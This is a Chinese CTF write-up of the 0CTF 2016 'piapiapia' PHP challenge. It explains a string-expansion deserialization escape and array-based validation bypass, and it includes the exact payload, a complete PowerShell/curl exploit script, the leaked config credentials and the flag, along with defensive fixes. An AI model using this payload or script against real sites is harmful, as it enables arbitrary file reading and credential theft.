---
title: "【web】 0CTF2016-piapiapia 反序列化字符串逃逸"
date: 2026-12-29 12:50:00
tags:
  - CTF
  - PHP反序列化
  - 字符串逃逸
  - 代码审计
  - 备份文件泄露
categories: buuctf-CTF-web
---

# [0CTF 2016] piapiapia — Writeup

## 一、题目信息

| 项目 | 内容 |
|---|---|
| 题目来源 | 0CTF 2016（本题打的是 CTF2 镜像，Imported from BUUCTF/CTFd #1844） |
| 题目名称 | piapiapia |
| 分类 | WEB / PHP / 反序列化、WEB / PHP / 文件读取、WEB / 文件泄露 / 备份文件泄露、WEB / PHP / 代码审计 |
| 难度 | 简单（1 分，1425 人解出） |
| 考点 | www.zip 源码泄露 → 代码审计 → PHP 反序列化字符串逃逸（长度膨胀型）→ 数组绕过标量校验 → 伪造 photo=config.php 读源码 |
| 靶机地址 | `https://xxxx.env.ctf2.wetolink.com/`（动态，带倒计时） |
| 工具 | 浏览器 / curl.exe（PowerShell）/ Burp Suite / 本地 Python 模拟器 |

## 二、考点判断

首页是普通登录框，页脚 Syclover 风格与 [极客大挑战 2019]PHP 系列同源。没给任何提示，直接开测：

1. 试 SQL 注入 → `filter()` 把 `'` 换 `_`、关键字换 `hacker`，语法全被打断，不是注入题。
2. 探备份文件：直接拿dirsearch去扫描网站发现`/www.zip` **直接 200**，400KB 源码到手（这是本题第一个考点：备份泄露）。`/profile.php.bak`、`/profile.php~` 也返回 200。那我们直接看源码（毕竟题目也暗示了是源码问题）

拿到源码后审计三处关键代码，攻击面就浮出来了。

## 三、源码审计（www.zip 里的因果链）

### ① 写入：update.php 把用户资料序列化后入库

```php
$profile['phone']    = $_POST['phone'];
$profile['email']    = $_POST['email'];
$profile['nickname'] = $_POST['nickname'];          // 用户可控，且可传数组
$profile['photo']    = 'upload/' . md5($file['name']);
$user->update_profile($username, serialize($profile));   // 先序列化
```

四个输入校验：phone 11 位数字、email 格式、nickname 只能字母数字且 ≤10 位、photo 5B~1MB。**nickname 的校验是 `preg_match` + `strlen`，遇到数组只 Warning 不拦截**——这是第一个绕过点。

### ② 污染：class.php 的 filter 在序列化之后做替换（根因）

```php
public function filter($string) {
    $escape = array('\'', '\\\\');
    $string = preg_replace($escape, '_', $string);

    $safe = array('select', 'insert', 'update', 'delete', 'where');
    return preg_replace($safe, 'hacker', $string);   // where(5字节)→hacker(6字节)，膨胀1字节
}
public function update_profile($username, $new_profile) {
    $new_profile = parent::filter($new_profile);     // 先序列化、后过滤 → 错序
    return parent::update($this->table, 'profile', $new_profile, $where);
}
```

**正常顺序应该是"先过滤输入、再序列化"**；这里反了。替换发生在序列化字符串上，`s:N:` 长度声明不会跟着改，但内容膨胀了——**长度声明与实际内容脱节**，反序列化的边界就能被推移。这是字符串逃逸的全部土壤。

### ③ 触发：profile.php 读库、反序列化、把 photo 当文件路径

```php
$profile = unserialize($user->show_profile($username));
// …
$photo = base64_encode(file_get_contents($profile['photo']));
// <img src="data:image/gif;base64,<?=$photo?>">
```

photo 被无条件 `file_get_contents` 并 base64 进页面——**只要能让 photo 变成 config.php，源码就出来了**。

## 四、字符串逃逸的算术（本题核心，一行行推）

### 目标结构

序列化后库里这串长这样（值简化）：

```
a:4:{s:5:"phone";s:11:"13800000000";s:5:"email";s:7:"a@b.com";
     s:8:"nickname";a:1:{i:0;s:204:"<我们注入的204字节>";}
     s:5:"photo";s:39:"upload/md5值";}
```

我们让 nickname 的值 = `where`×N + 尾巴。filter 后 where→hacker，值区域**膨胀 N 字节**，但声明 `s:204:` 不变。反序列化时 PHP 只认声明：**吞 204 字节就停下来找 `";`**。如果膨胀量恰好把尾巴"挤"到声明边界之外，尾巴就会被解析器当成**新的结构化元素**而不是字符串内容。

### 精确解：34 个 where + 34 字节尾巴

```
尾巴 T  = ";}s:5:"photo";s:10:"config.php";}   共 34 字节
序列化时声明长度 = 34×5 + 34 = 204            (where×34=170 + 尾巴34)
filter 后值实际长 = 34×6 + 34 = 238            (每个where膨胀1字节)

反序列化吞 204 字节 = hacker×34 整段(恰好204)
  → 游标停在尾字节，接下来读到 ";   ← 合法闭合字符串！
  → }                 ← 关闭 nickname 数组
  → s:5:"photo";s:10:"config.php";  ← 被解析为新的 photo 元素！
  → }                 ← 关闭外层 a:4
  → 剩余原始内容全部成为被忽略的尾部垃圾（unserialize 容忍）
  
  nickname[]传入的内容：
wherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewhere";}s:5:"photo";s:10:"config.php";}

```

**为什么是 34 不是 33**：尾巴 34 字节，需要恰好 34 字节的膨胀量把它顶出边

界。33 个 where 只膨胀 33 字节，声明会吞到尾巴中间某个字符，接下来的语法标记错位，unserialize 整串返回 false——**数目是精确解，差 1 个全盘崩**。

### 尾巴为什么必须 `";` 开头（我实测踩的坑）

PHP 序列化字符串元素的结尾固定是 `";`（引号+分号）：

```
s:10:"config.php";
                 └┘ 这两个字符是语法标记: 引号 + 分号
```

逃逸尾巴的第一件事必须是**合法闭合被逃逸的字符串**。我第一次把尾巴写成 `"}`（引号+花括号），结果 34 个 where 照样失败——因为吞完 204 字节后解析器读到"引号后面跟花括号"，不是合法语法，unserialize 整串 false。**`";` 与 `"}` 就差一个字符的位置，结果天壤之别。**

注入尾巴的通用骨架（记住这个顺序）：

```
";     ← 第1步: 合法闭合被逃逸的字符串
}      ← 第2步: 关闭当前容器(数组/对象)
<伪造的序列化元素>   ← 第3步: 如 s:5:"photo";s:10:"config.php";
}      ← 第4步: 关闭外层
```

## 五、复现实录

### 第 1 步：拿源码

```
GET /www.zip  → 200, 400,908 字节
解开: class.php / config.php / index.php / profile.php / register.php / update.php
```

### 第 2 步：注册 + 登录（任意账号，如 admin1/123456）

登录后会话存储在 PHPSESSID。

### 第 3 步：构造表单 POST（关键在 nickname）

四个字段：

| 字段 | 值 |
|---|---|
| phone | `13800000000` |
| email | `a@b.com` |
| **nickname[]** | `where`×34 + `";}s:5:"photo";s:10:"config.php";}`（总长 204） |
| photo | 任意小文件 |

payload 原样（34 个 where）：

```
wherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewhere";}s:5:"photo";s:10:"config.php";}
```

**为什么参数名是 `nickname[]`**（带方括号）：让 PHP 把它收成**数组**。update.php 的校验：

```php
preg_match('/[^a-zA-Z0-9_]/', $_POST['nickname'])   // 数组 → Warning + 返回 false → !false = true 通过
strlen($_POST['nickname']) > 10                       // 数组 → Warning + null → false → 通过
```

字符串形态会被"≤10 位字母数字"卡死（payload 204 字符）；数组形态两条校验全部旁路。**这是 PHP CTF 的万能形态**：`xx[]=` 绕过一切标量校验（preg_match / strlen / md5 / strcmp 同族）。副作用是页面顶部多两条 Warning，无视即可。

浏览器提交法（不开 Burp）：update 表单页 F12 → 选中 Nickname 输入框 → 把 `name="nickname"` 改成 `name="nickname[]"` → 正常填表提交。

Burp 提交法：拦到 POST 后改两处——`name="nickname"` 加 `[]`，值替换为上面 204 字节串。

### 第 4 步：验证写入

响应（Warning 是数组校验的预期产物）：

```
Warning: preg_match() expects parameter 2 to be string, array given ... on line 15
Warning: strlen() expects parameter 2 to be string, array given ... on line 15
Update Profile Success!<a href="profile.php">Your Profile</a>
```

### 第 5 步：读 profile.php 收 flag

GET /profile.php，成功时两个标志：

1. `<h3>Hi Array</h3>`、`Phone: 13800000000` 显示出来（说明 unserialize 成功，nickname 是数组所以回显 Array）
2. 头像变破损图，`<img src="data:image/gif;base64,PD9waHAK...">`（268 字节）

在线base64解码（PowerShell / 浏览器地址栏 `data:text/plain;base64,`+粘贴 均可）：

```php
<?php
$config['hostname'] = '127.0.0.1';
$config['username'] = 'root';
$config['password'] = 'qwertyuiop';
$config['database'] = 'challenges';
$flag = 'CTF2{ab7e5c9d-f562-4d08-b868-c45e2463372c}';
?>
```

### 过关路线回顾

```
www.zip 泄露 → 源码审计：filter 在 serialize 之后（错序）
  │
  ├─ update: nickname[] = where×34 + ";}s:5:"photo";s:10:"config.php";}"
  │     数组绕过 preg_match/strlen；序列化声明 s:204:
  ├─ filter: where→hacker，值膨胀34字节，边界外推
  ├─ unserialize: 吞204字节=hacker×34；尾巴恰好顶出成新元素
  │     ";闭合 → }关数组 → photo=config.php → }关外层
  └─ profile: file_get_contents(config.php) → base64 进 <img> → 解码得 flag
```

## 六、完整直通命令

```powershell
$b = 'https://kgvm4myplzfsgqvrgxhbfirygy.env.ctf2.wetolink.com'

# 注册+登录
curl.exe -s -d "username=zzqa12&password=zzqa12" "$b/register.php"
curl.exe -s -c .temp\ck.txt -d "username=zzqa12&password=zzqa12" "$b/index.php" -o NUL

# 构造 payload 并提交（从文件读，避免手敲错）
$tail = '"' + ';' + '}' + 's:5:' + [char]34 + 'photo' + [char]34 + ';' +
        's:10:' + [char]34 + 'config.php' + [char]34 + ';}'
$nick = ('where' * 34) + $tail          # 204 字节; 尾巴务必 ";} 开头
[IO.File]::WriteAllBytes('.temp\nick.txt', [Text.Encoding]::UTF8.GetBytes($nick))

$resp = & curl.exe -s -b .temp\ck.txt `
  -F 'phone=13800000000' -F 'email=a@b.com' `
  -F 'nickname[]=<.temp/nick.txt' `
  -F 'photo=@.temp/ph.bin' "$b/update.php"
$resp -match 'Success'    # 应输出 True

# 收 flag
$prof = (& curl.exe -s -b .temp\ck.txt "$b/profile.php") -join ''
$b64 = [regex]::Match($prof, 'base64,([A-Za-z0-9+/=]+)').Groups[1].Value
[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b64))
```

## 七、踩坑记录

| 现象 | 原因 | 解决 |
|---|---|---|
| 33 个 where，photo 空、`Filename cannot be empty` | 膨胀33字节 ≠ 尾巴34字节，声明吞到尾巴中间，语法错位，unserialize 整串 false | **恰好 34 个**：尾巴几字节就几个 where（1:1 抵消） |
| 34 个 where 仍然失败 | 尾巴开头写成了 `"}`（引号+花括号），PHP 字符串结尾语法要求 `";`（引号+分号），一字之序全盘崩 | 尾巴骨架固定：`";`→`}`→伪造元素→`}` |
| 手敲 where×34 多打了 2 个（36 个）也算不出来 | 数目必须精确；眼数长串必错 | 程序拼接 `('where' * 34) + $tail`，或总长自检 =204 |
| `Update Success` 但 profile 永远空 | **坏数据不会自愈**：错误的 POST 也算写入成功，坏串留在库里持续覆盖；后续正确 POST 因缺字段/会话变化没真正写入时，库里还是坏串 | 每次重试都用**完整四字段**的 POST 覆盖；换账号开新局最干净 |
| 浏览器/两个账号看不到对方的 flag | profile 按 username 存库，A 账号写入的数据 B 账号看不到 | 同一账号写入+读取闭环验证 |
| Payload 手敲入 Burp 后长度不对 | Burp 粘贴时丢字符/多空格 | 粘贴后在 Request 面板看字节数（应 204），Ctrl+F 自检：搜 `\"}` 应无结果 |
| 眼看靶机倒计时烧完 | 逃逸题试错成本高，盲发包一轮 30 秒 | **先本地模拟再发包**：写个严格 unserialize 解析器推演全链，两次都是靠它定位的 bug |

## 八、知识点总结

### 1. 反序列化字符串逃逸的本质

序列化格式里，**值的长度以明文声明**（`s:204:"..."`）。只要"声明长度"与"实际内容长度"能被弄出偏差，解析边界就能被推移，外部输入就能越权变成**结构**的一部分。本题的偏差来源是"替换发生在序列化之后"；另一类经典来源是"替换让字符串变短"（收缩型逃逸，思路相反：内容变短需要更多字符去垫）。

| 类型 | 替换效果 | 逃逸方向 | 典型题 |
|---|---|---|---|
| 膨胀型（本题） | where→hacker，5→6 字节 | 尾巴被"顶出"声明区成为新元素 | piapiapia |
| 收缩型 | hacker→xx，6→2 字节 | 需要注入更多字符去"填满"声明 | [网鼎杯]unserialize 等 |

### 2. 修复顺序是根因

```php
// 错误（本题）: 先序列化，后过滤 → 长度声明失效
parent::filter(serialize($profile));

// 正确: 先过滤输入，再序列化 → 声明永远与内容一致
serialize(array_map('filter', $profile));
```

更本质的防御：**不要把序列化数据交由客户端可影响的通道存储后再反序列化**；必须如此时，对序列化串做 HMAC 签名，读取时先验签。

### 3. 数组绕过标量校验（PHP 通杀技）

`xx[]=` 让参数变数组，`preg_match()` / `strlen()` / `md5()` / `strcmp()` / `substr()` 收到数组统一 "expects parameter to be string, array given" Warning + 返回 false/null，若校验写法是 `!preg_match(...)` 或 `== false` 判断，就全部被旁路。防御：先 `is_string()` 白名单，再校验内容。

### 4. unserialize 的容错特性（逃逸的帮手）

- 解析成功后**忽略尾部垃圾**——注入元素后面的原始残骸不用清理；
- 任一元素的长度/闭合不合法则**整串返回 false**（不是跳过）——所以数目差 1、字符序差 1 都是全盘皆输，没有"部分生效"。

### 5. 本地严格模拟器的价值（方法论）

两次排错（33/34 之差、`";`/`"}` 之差）**都不是靠靶机试出来的**，是本地写了个严格 unserialize 解析器（约 40 行 Python，零依赖）逐字节推演定位的。流程：

```
serialize(模拟) → filter(模拟) → 严格解析(报出错的位置和字符)
```

靶机试错一轮 30 秒还烧倒计时；本地模拟一轮 1 秒且直接报"pos=299: 期望';' 实得'}'"。**凡是"长度/边界/编码"类问题，先建本地模拟器再发包**，这个习惯比任何 payload 库都值钱。

### 6. 防御视角

- `file_get_contents($profile['photo'])`：路径必须白名单（只允许 `upload/` 前缀 + realpath 校验），本题 photo 直接来自反序列化数据，等于任意文件读取；
- 密码 `qwertyuiop` 明文入库、root 连库：最小权限与凭据管理双双缺失（顺手把数据库凭据也带出来了，这类信息只留在本地复现记录）；
- `www.zip`、`.bak`、`~` 部署在线上：发布流程要剔除备份文件，Web 层再拦一道（本题 /www.zip 直接 200）。

## 九、Flag

```
CTF2{ab7e5c9d-f562-4d08-b868-c45e2463372c}
```

---

## 附录 A：逃逸前后的完整序列化串对照

**入库前（filter 之前）**，nickname 值 = where×34 + 尾巴：

```
a:4:{s:5:"phone";s:11:"13800000000";s:5:"email";s:7:"a@b.com";
s:8:"nickname";a:1:{i:0;s:204:"where where where ... where";}s:5:"photo";s:10:"config.php";}";
}s:5:"photo";s:39:"upload/xxx";}    ← 原始 photo 部分还在尾部
```

**入库后（filter 之后）**，where→hacker，值区域膨胀 34 字节：

```
a:4:{s:5:"phone";s:11:"13800000000";s:5:"email";s:7:"a@b.com";
s:8:"nickname";a:1:{i:0;s:204:"hacker×34(恰好204字节)";}s:5:"photo";s:10:"config.php";}"
; }s:5:"photo";s:39:"upload/xxx";}   ← 注入的 photo 生效，原 photo 成垃圾
```

反序列化结果：`{phone: "13800000000", email: "a@b.com", nickname: ["hacker..."], photo: "config.php"}` → `file_get_contents("config.php")` → base64 回显。

## 附录 B：本地严格 unserialize 模拟器（零依赖 Python，节选）

```python
def strict_unserialize(s):
    pos = [0]
    def read(n):
        r = s[pos[0]:pos[0]+n]
        if len(r) < n: raise ValueError('pos=%d 缺 %d 字节' % (pos[0], n))
        pos[0] += n; return r
    def parse():
        t = read(1)
        if t == 'a':
            read(1); n = ''
            while (c := read(1)) != ':': n += c
            read(1); out = []
            for _ in range(int(n)):
                k = parse(); v = parse(); out.append((k, v))
            read(1); return out
        if t == 'i':
            read(1); n = ''
            while (c := read(1)) != ';': n += c
            return int(n)
        if t == 's':
            read(1); n = ''
            while (c := read(1)) != ':': n += c
            read(1); val = read(int(n))
            c1, c2 = read(1), read(1)
            if c1 + c2 != '";':
                raise ValueError('pos=%d 期望 \'" ;\' 实得 %r' % (pos[0], c1+c2))
                # 两次排错都是在这行报出来的
            return val
        raise ValueError('pos=%d 未知类型 %r' % (pos[0], t))
    return parse()[0], s[pos[0]:]   # (解析结果, 被忽略的尾部)
```

用法：`serialize → filter` 两步自己模拟，最后 `strict_unserialize(after)`。失败会精确报出**错在第几个字节、期望什么、实得什么**——比拿靶机当调试器快两个数量级。

## 附录 C：调试时间线（真实顺序）

| 轮次 | 尝试 | 结果 | 定位手段 |
|---|---|---|---|
| 1 | 33 个 where + 正确尾巴 | unserialize false，photo 空 | 本地模拟：膨胀 33 ≠ 尾巴 34 |
| 2 | 34 个 where + **错序尾巴 `"}`** | 仍 false | 本地模拟：pos=299 期望 `";` 实得 `"}` ← 尾巴序错了 |
| 3 | 34 个 where + 正确尾巴 `";}` | UPDATE-OK，photo=config.php，B64 268 字节，flag 到手 | 靶机实测 |


